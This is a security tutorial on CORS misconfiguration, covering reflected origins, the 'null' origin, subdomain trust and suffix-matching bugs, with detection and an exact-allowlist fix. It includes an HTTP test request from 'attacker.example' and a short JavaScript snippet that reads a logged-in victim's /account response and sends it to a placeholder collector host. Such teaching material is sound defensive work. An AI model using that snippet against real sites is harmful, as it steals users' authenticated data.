---
title: "CORS Misconfiguration: When the Application Trusts Any Origin"
description: "How permissive CORS policies let attacker-controlled pages read authenticated responses, and how to configure origin trust safely."
category: "web-application"
date: 2026-12-15
tags: ["web-application","cors","cross-origin"]
featured: false
draft: false
---

Cross-Origin Resource Sharing is a browser mechanism that relaxes the same-origin policy on request. When an application gets that relaxation wrong, the effect is not a blocked page but a readable one: any site the user visits can fetch sensitive responses with the user's cookies attached. CORS bugs are trust bugs, and the fix is to decide exactly which origins should read which responses, rather than trusting whatever origin header arrives.

## Overview

The same-origin policy stops one origin from reading a response fetched by another origin. That baseline is why attacker sites cannot simply call an API used by another site and read the result. CORS lets a server opt out of that restriction for chosen origins. The browser sends an `Origin` header, and if the response names that origin and allows credentialed access, the browser lets the calling script read the body.

The core misconfiguration is simple: the server echoes whatever `Origin` it receives back in `Access-Control-Allow-Origin` and sets `Access-Control-Allow-Credentials: true`. That single behaviour says "any website may read this authenticated response". Related variants trust `null`, trust every subdomain regardless of scheme, or use substring and regex checks that match unintended values.

## How it works

CORS is enforced by the browser, not by the server. For simple cross-origin requests, such as a `GET` without custom headers, the browser sends the request complete with cookies, then decides whether to release the response based on the response headers. Preflight `OPTIONS` exchanges happen only for non-simple methods and headers. It follows that an endpoint may receive and process a request even when CORS would block the reading, so CORS is not a CSRF defence.

Testing starts with a request and a chosen origin:

```http
GET /account HTTP/1.1
Host: <target>
Origin: https://attacker.example
Cookie: session=<session-cookie>
```

A vulnerable response looks like this:

```http
HTTP/1.1 200 OK
Access-Control-Allow-Origin: https://attacker.example
Access-Control-Allow-Credentials: true
```

Both headers matter. The first names the calling origin; the second permits cookies to be attached and counted. With both present, the browser treats the response as readable by `https://attacker.example`. Change the `Origin` header to an arbitrary value: if it is echoed, the policy is reflecting, not reviewing.

## Exploitation patterns

### Reflecting the caller

An attacker page on any domain can issue a credentialed fetch and send the result elsewhere. The target URL and a collector are the only values it needs:

```javascript
fetch("https://<target>/account", { credentials: "include" })
  .then((r) => r.text())
  .then((t) => fetch("https://<collector>/log?d=" + encodeURIComponent(t)));
```

A simple GET with no custom headers avoids a preflight, so the browser sends the request with the victim's cookie and, when the response echoed both headers, hands the body to the script. The exploit does not need to know anything about the application; it just needs a logged-in victim who opens the page.

One useful nuance for testers: modern browsers default cookies to `SameSite=Lax`, which blocks them from cross-site subresource requests and can break this chain. That is a mitigation, not a fix. Applications that use `SameSite=None` for cross-site embedding, or older browsers, remain exposed, and the CORS policy is still wrong.

### The "null" origin

Browsers send `Origin: null` from sandboxed frames, `data:` URLs, and some local documents. Applications that explicitly allow `null` usually imagine it is a harmless unknown; in reality any site can create a sandboxed iframe that produces exactly that value. A page with a `srcdoc` frame runs in an opaque origin, can call the target with credentials, and can exfiltrate the result. Because `null` is easy to generate deliberately, it should never appear in an allow list.

### Trusted subdomains and insecure schemes

Policies sometimes accept `*.target.example` or match any origin ending in `target.example`, without checking the scheme. A subdomain is a different origin, so this hands access to the whole subdomain estate, including forgotten apps, user content, and any host served over plain HTTP. Plain HTTP is especially dangerous: traffic on an untrusted network can be intercepted, so an attacker can obtain script execution on that subdomain without breaking anything.

Such policies are also prone to string matching bugs. A suffix check written as `origin.endsWith("target.example")` also accepts `attacker-target.example`. A prefix check accepts `target.example.evil.invalid`. The correct comparison parses the URL, lowercases the host, and compares against an exact set of origins.

## Detection and prevention

Send several origin values when testing, not just one. Use an attacker domain, `null`, a sibling subdomain over HTTP, and malformed values such as suffix tricks. Check whether `Access-Control-Allow-Origin` mirrors the value and whether `Access-Control-Allow-Credentials: true` is present. Confirm whether a response carries `Vary: Origin`; without it, shared caches can serve the approval for one origin to another.

The defensible configuration is an exact allowlist of full origins, compared after parsing. Do not use reflection, substring, or regex matching on raw header values. Never allow `null`. Do not combine a wildcard with credentials, and do not trust subdomains or HTTP origins unless every host in that set is documented, secure, and under your control. Grant CORS only to endpoints that genuinely need cross-origin reading; keep account and admin endpoints same-origin only.

Finally, treat CORS as a browser control rather than authorisation. Knowing which origin may read a response says nothing about whether a request should have been accepted. Keep authentication and object-level authorisation strict, use CSRF tokens and `SameSite` cookies where relevant, set `Vary: Origin`, and log unexpected origins so reflection can be found before it is abused.

## Key takeaways

- CORS is the server telling browsers which origins may read responses; reflecting arbitrary origins with credentials turns that into data theft.
- `null`, subdomains, and HTTP origins are not trust boundaries, and suffix or prefix checks create origins out of attacker-controlled text.
- Test by varying the `Origin` header and checking both `Access-Control-Allow-Origin` and `Access-Control-Allow-Credentials`.
- Use an exact parsed allowlist, HTTPS only, minimal endpoint coverage, `Vary: Origin`, and normal CSRF and authentication enforcement.
